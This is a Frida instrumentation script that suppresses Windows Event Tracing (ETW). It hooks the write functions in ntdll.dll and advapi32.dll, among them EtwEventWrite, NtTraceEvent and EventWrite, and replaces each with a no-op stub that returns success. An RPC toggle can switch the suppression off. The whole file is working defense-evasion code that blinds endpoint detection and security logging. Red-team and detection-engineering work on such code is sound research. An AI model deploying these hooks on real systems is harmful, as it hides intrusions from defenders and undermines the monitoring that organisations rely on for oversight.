/*
 * ETW provider suppression — no-ops Windows Event Tracing write entry points.
 * Replaces ntdll EtwEventWrite* / NtTraceEvent / NtTraceControl and advapi32
 * EventWrite / EventWriteEx / EventWriteTransfer / EventWriteString with stubs.
 * RPC: setEnabled(bool) / isEnabled()
 * Target: ntdll.dll, advapi32.dll
 * Tested: Frida 16+, Windows 10/11 x64
 * License: see repo LICENSE
 */
"use strict";

const TARGET_PROCESS = null;
let enabled = true;

function allowed() {
    return !TARGET_PROCESS || !!(Process.mainModule && TARGET_PROCESS.test(Process.mainModule.name));
}

function findExport(mods, name) {
    for (const m of mods) {
        let mod = null;
        try { mod = Process.getModuleByName(m); } catch (_) { continue; }
        try { return mod.getExportByName(name); } catch (_) {
            try { const p = mod.findExportByName(name); if (p) return p; } catch (e) {
                console.log(`[!] etw lookup ${name}: ${e.message}`);
            }
        }
    }
    return null;
}

function patchNoop(addr, label, sig) {
    if (!addr) return false;
    let orig = null;
    try { orig = new NativeFunction(addr, "int", sig); } catch (e) {
        console.log(`[!] etw native fn ${label}: ${e.message}`);
        return false;
    }
    const stub = new NativeCallback(function () {
        if (enabled) return 0;
        try { return orig.apply(null, Array.prototype.slice.call(arguments)).toInt32(); }
        catch (e) { console.log(`[!] etw passthrough ${label}: ${e.message}`); return 0; }
    }, "int", sig);
    try {
        Interceptor.replace(addr, stub);
        console.log(`[etw] suppressed ${label}`);
        return true;
    } catch (e) {
        console.log(`[!] etw replace ${label}: ${e.message}`);
        return false;
    }
}

function install() {
    if (install.done) return true;
    let ok = false;
    const exps = [
        ["ntdll.dll", "EtwEventWrite", ["pointer", "pointer", "uint32", "pointer"]],
        ["ntdll.dll", "EtwEventWriteFull", ["pointer", "pointer", "pointer", "pointer", "pointer", "uint32", "uint32", "pointer", "pointer", "pointer"]],
        ["ntdll.dll", "EtwEventWriteEx", ["pointer", "pointer", "uint64", "uint32", "uint32", "pointer", "uint32", "uint32", "pointer", "pointer", "pointer"]],
        ["ntdll.dll", "EtwEventWriteString", ["pointer", "uint8", "uint32", "pointer"]],
        ["ntdll.dll", "EtwEventWriteTransfer", ["pointer", "pointer", "pointer", "pointer", "uint32", "uint32", "pointer", "pointer", "pointer", "pointer"]],
        ["ntdll.dll", "NtTraceEvent", ["pointer", "uint32", "uint32", "pointer"]],
        ["ntdll.dll", "NtTraceControl", ["uint32", "pointer", "uint32", "pointer", "uint32", "pointer"]],
        ["advapi32.dll", "EventWrite", ["pointer", "pointer", "uint32", "pointer"]],
        ["advapi32.dll", "EventWriteEx", ["pointer", "uint64", "uint64", "uint32", "uint32", "pointer", "uint32", "uint32", "pointer", "pointer"]],
        ["advapi32.dll", "EventWriteTransfer", ["pointer", "pointer", "pointer", "pointer", "uint32", "uint32", "pointer", "pointer", "pointer"]],
        ["advapi32.dll", "EventWriteString", ["pointer", "uint8", "uint64", "pointer"]]
    ];
    for (const [mod, name, sig] of exps) {
        const p = findExport([mod], name);
        if (p && patchNoop(p, `${mod}!${name}`, sig)) ok = true;
    }
    if (ok) {
        install.done = true;
        console.log("[*] ETW provider suppression hooks installed.");
    }
    return ok;
}

rpc.exports = {
    setEnabled(v) { enabled = !!v; },
    isEnabled() { return enabled; }
};

if (!allowed()) {
    console.log("[-] Not target process, refusing.");
} else if (!install() && Process.attachModuleObserver) {
    Process.attachModuleObserver({
        onAdded(m) { if (/^(ntdll|advapi32)\.dll$/i.test(m.name)) install(); }
    });
}
